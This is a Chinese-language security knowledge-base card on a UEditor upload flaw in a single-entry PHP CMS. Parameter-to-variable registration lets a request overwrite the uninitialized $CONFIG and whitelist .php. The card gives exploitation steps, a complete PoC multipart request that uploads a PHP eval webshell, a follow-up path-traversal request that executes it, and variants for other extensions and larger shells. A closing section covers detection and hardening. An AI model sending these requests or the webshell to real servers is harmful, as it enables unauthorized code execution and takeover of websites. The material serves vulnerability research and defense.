---
id: web-generic-file-upload-ueditor-action-upload-config-variable-register-overwrite
title: 被 include 的 UEditor action_upload.php 未加载 config.json：$CONFIG 未初始化，被 CMS 的 $$key 参数注册接管——CONFIG[fileAllowFiles][]=.php、CONFIG[fileFieldName]=file、CONFIG[filePathFormat]=/upload/info、CONFIG[fileMaxSize]=999 改写上传白名单上传 info.php
type: scenario
domain: web
path: web/generic/file-upload
technique: ueditor-uninitialized-config-variable-register-upload
tags:
- php
- ueditor
- file-upload
- variable-variables
- variable-override
- config-override
- allowfiles
- getshell
- cms
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1401
  verified_at: '2026-12-20T01:34:31+08:00'
  notes: 已对照原文代码与 01.jpg Burp 请求参数核对 CONFIG 覆盖与 multipart；修正失效 wikilink；未复现。
url: /docs/web/generic/file-upload/web-generic-file-upload-ueditor-action-upload-config-variable-register-overwrite/
draft: false
kb_aliases:
- UEditor action_upload 变量注册覆盖 CONFIG
- $$key 注册 CONFIG[fileAllowFiles] 上传 php
- action_upload.php 未初始化 $CONFIG
- 可变变量覆盖上传白名单 getshell
- CONFIG filePathFormat /upload/info 上传
---

## 一句话结论

UEditor PHP 版的 `static/ueditor/ueapi/action_upload.php` 依赖同目录 `config.json` 定义的全局 `$CONFIG`（`fileAllowFiles`、`fileFieldName`、`filePathFormat`、`fileMaxSize`）构造 `Uploader`；但在单入口 CMS 里该文件被 `index.php` 的 `action` 参数路径穿越 include 时并没有加载 `config.json`，`$CONFIG` 处于未初始化状态。而 `global.php` 会把 GET/POST 每个参数 `$$key = addslashes_yec($value)` 注册为同名全局变量——于是传 `CONFIG[fileAllowFiles][]=.php`、`CONFIG[fileFieldName]=file`、`CONFIG[filePathFormat]=/upload/info`、`CONFIG[fileMaxSize]=999` 即可接管 `$CONFIG`，让 `Uploader::checkType()` 放行 `.php` 并把 `info.php` 写到 `/upload/info.php`，getshell。

## 原理

- **UEditor 上传接口读全局 `$CONFIG`**：`action_upload.php` 中
  ```php
  $config = array(
      "pathFormat" => $CONFIG['filePathFormat'],
      "maxSize" => $CONFIG['fileMaxSize'],
      "allowFiles" => $CONFIG['fileAllowFiles']
  );
  $fieldName = $CONFIG['fileFieldName'];
  /* 生成上传实例对象并完成上传 */
  $up = new Uploader($fieldName, $config, $base64);
  ```
  正常入口会先加载同目录 `config.json` 赋值给 `$CONFIG`（原配置 `fileFieldName: upfile`、`filePathFormat: /upload/file/{catname}{yyyy}{mm}{dd}/{fname}`、`fileMaxSize: 51200000`、`fileAllowFiles` 仅图片/视频/压缩/文档白名单，不含 `.php`）。但这条包含链里没有加载 `config.json`，`$CONFIG` 未定义。
- **可变变量注册任意全局变量**：`global.php` 在 `StopAttack` 之后执行 `if (!empty($_GET)) { foreach($_GET AS $key => $value) $$key = addslashes_yec($value); }`（POST 同样一段）；`addslashes_yec` 对数组递归 `array_map('addslashes_yec', $val)`，最终 `addslashes`。参数名即变量名：`CONFIG[fileAllowFiles][]=.php` 就产生 `$CONFIG = ['fileAllowFiles'=>['.php'], ...]`（`$CONFIG` 不在 `$_GET['_SESSION']` 等 unset 名单里）。
- **字段对应**：`fileAllowFiles` → `allowFiles`（`checkType()` 比较上传文件扩展名是否在白名单）；`fileFieldName` → `new Uploader($fieldName,...)` 的 `$this->fileField`，决定读 `$_FILES[$this->fileField]`，与 multipart 表单字段名（`name="file"`）一致即可；`filePathFormat` → `getFilePath()` 的保存路径模板，直接写 `/upload/info`；`fileMaxSize` → `checkSize()` 上限（999 为原文取值，够装小马即可）；`catname=upload` 供模板占位 `{catname}`（本 payload 模板未用占位符）。
- **Uploader 流程**：`Uploader::__construct($fileField, $config, $type="upload")` 按 `$type` 分派（`remote`→`saveRemote()`、`base64`→`upBase64()`、否则 `upFile()`），本轮走 `upFile()`：取 `$_FILES[$this->fileField]` → `is_uploaded_file($file['tmp_name'])` 等校验 → `oriName`/`fileSize`/`getFileExt()` → `checkSize()` → `checkType()`（用 `allowFiles` 判定，加了 `.php` 即通过）→ `mkdir(dirname, 0777, true)` → `move_uploaded_file($file['tmp_name'], $this->filePath)` 落盘，成功置 `stateMap[0]`。
- **为何文件能跑到该接口里**：`action_upload.php` 是独立脚本，直接访问会被 `if (!defined('in_mx')) exit('Access Denied')` 挡住；经单入口 `action` 参数路径穿越 include 后 `in_mx` 已由 `index.php` 定义，守卫通过并执行——未初始化全局变量 + 参数注册的组合才在该场景成立（见关联卡）。
- **落盘与访问**：原文 PoC 设 `filePathFormat=/upload/info`、上传文件名 `info.php`，UEditor 模板展开后拼接原扩展名，最终文件为 `/upload/info.php`。系统 `.htaccess` 在开启 mod_rewrite 时把 `*.html` 重写到 `index.php?p=...` 使上传目录 shell 不能直接访问，故用 `index.html?action=../../upload/info` 包含执行（`./inc/lib/../../upload/info.php`）。
- **边界**：成立依赖①目标 CMS 存在参数→全局变量注册（`$$key`/`extract` 等）且先于 include 执行；②`action_upload.php` 在被包含路径下确实不加载 `config.json`（不同 UEditor 版本/封装可能不同）；③`StopAttack` 黑名单不匹配 payload 值（`.php`、`/upload/info`、`file`、`999`、`upload` 均不命中 SQLi/XSS 正则；数组值 `implode` 后同样不命中）；④upload 目录可写且 PHP 可执行。

## 触发条件

- 目标 CMS 具备 `$$key = addslashes(...)` 一类全局变量注册（原始 `$_GET`/`$_POST` 键名可控，未过滤 `CONFIG` 这类合法变量名）。
- UEditor 的 `action_upload.php` 可经单入口 `action` 参数（或其它 LFI 原语）被包含执行，且该上下文中 `$CONFIG` 未初始化（没读 `config.json`）。
- `Uploader` 类可被自动加载/已加载，`$_FILES` 的 multipart 字段名与 `fileFieldName` 一致。
- Web 服务器可执行上传目录下的 `.php`（或可再用包含原语执行落盘文件）。

## 利用步骤

1. 先走 action 包含：`/index.html?action=../../static/ueditor/ueapi/action_upload`（或 `/index.php?action=...`，`p` 默认 `index`）。
2. 在同一请求里带上覆盖 `$CONFIG` 的参数：`CONFIG[fileAllowFiles][]=.php`、`CONFIG[fileFieldName]=file`、`CONFIG[filePathFormat]=/upload/info`、`CONFIG[fileMaxSize]=999`、`catname=upload`。
3. multipart 表单字段 `name="file"`、`filename="info.php"`，正文为一句话/冰蝎等 PHP shell（原文 Content-Length 176，远小于 999）。
4. 上传成功即落盘 `/upload/info.php`；直接访问被 `.htaccess` 改写拦截时，用 `GET /index.html?action=../../upload/info` 包含执行。
5. 管理/清理 shell，记录时间线。

## PoC

```http
POST /index.html?action=../../static/ueditor/ueapi/action_upload&CONFIG[fileAllowFiles][]=.php&CONFIG[fileFieldName]=file&CONFIG[filePathFormat]=/upload/info&CONFIG[fileMaxSize]=999&catname=upload HTTP/1.1
Host: <target>
Content-Type: multipart/form-data; boundary=---------------------------boundary
Content-Length: 176
Connection: close

-----------------------------boundary
Content-Disposition: form-data; name="file"; filename="info.php"
Content-Type: application/octet-stream

<?php @eval($_POST['x']); ?>
-----------------------------boundary--
```

```http
# 上传落盘 /upload/info.php 后，受 .htaccess 影响时代替直接访问：
GET /index.html?action=../../upload/info HTTP/1.1
Host: <target>
```

说明：`CONFIG[...]` 是以参数名做变量变量注册的（不是普通配置文件读取），字段名与 `config.json` 的 `file*` 键一致；`filePathFormat` 直接是落盘路径模板（不含扩展名，由 Uploader 拼原扩展名 `.php`）。

## 变体与关联

- **前置条件-单入口 action 参数穿越**：[[web-php-file-inclusion-single-entry-action-param-traversal-ueditor]]（`@include("./inc/lib/".$_REQUEST["action"].".php")` 路径穿越并绕过 `in_mx` 守卫）。
- **UEditor 上传配置/路径覆盖同族**：[[web-generic-file-upload-mcms-ueditor-jsonconfig-allowfiles-jspx-rce]]（客户端 jsonConfig 合并到配置，Java 场景 jspx）、[[web-generic-file-upload-ueditor-filepathformat-traversal]]（filePathFormat 模板穿越任意写）、[[web-generic-file-upload-ueditor-default-whitelist-xml-xss]]（默认白名单含 `.xml`）、[[web-generic-file-upload-thinkcmfx-ueditor-uploadsetting-null-exts-checkext-bypass]]。
- **PHP 可变变量/参数注册同族**：[[web-php-dcr-cms-variable-register-unlink-dir-arbitrary-delete]]、[[web-generic-auth-duomicms-variable-override-session-forge]]、[[web-php-seacms-variable-override-session-admin-hashstr-getshell]]。
- **变体**：把 `fileFieldName` 改为任意表单字段名、`filePathFormat` 指向其它可写目录（如 `/static/ueditor/ueapi/` 或上传目录）；`CONFIG[fileMaxSize]` 设大以传大马；`CONFIG[fileAllowFiles][]` 可加 `.phtml`/`.php5` 等；若 `$base64=true` 分支可达，还可用 base64 写文件。
- **边界**：若 CMS 不做参数注册、或 `action_upload.php` 自身 `require config.json`（覆盖 `$CONFIG` 顺序在后），则不成立。

## 检测与防御

- **UEditor 侧**：`action_upload.php` 必须 `require` 自己的 `config.json` 并把配置固定在局部变量/常量里，禁止依赖未初始化的全局 `$CONFIG`；上传白名单服务端硬编码且不接收外部配置。
- **CMS 侧**：删除 `$$key`/`extract` 式参数注册，改为显式读取所需参数（白名单键）；`action` include 参数做白名单 + `realpath` 校验（见关联卡）。
- **检测**：请求参数里出现 `CONFIG[`、`fileAllowFiles`、`fileFieldName`、`filePathFormat` 等键名，或 `action=` 带 `../` 指向 `ueapi/action_upload` 的组合；关注 upload 目录新出现的 `.php` 文件与对 `index.html?action=../../upload/...` 的访问。
- **响应**：下线旧 UEditor 接口、升级/打补丁，排查并清除 webshell，审计 upload 目录。
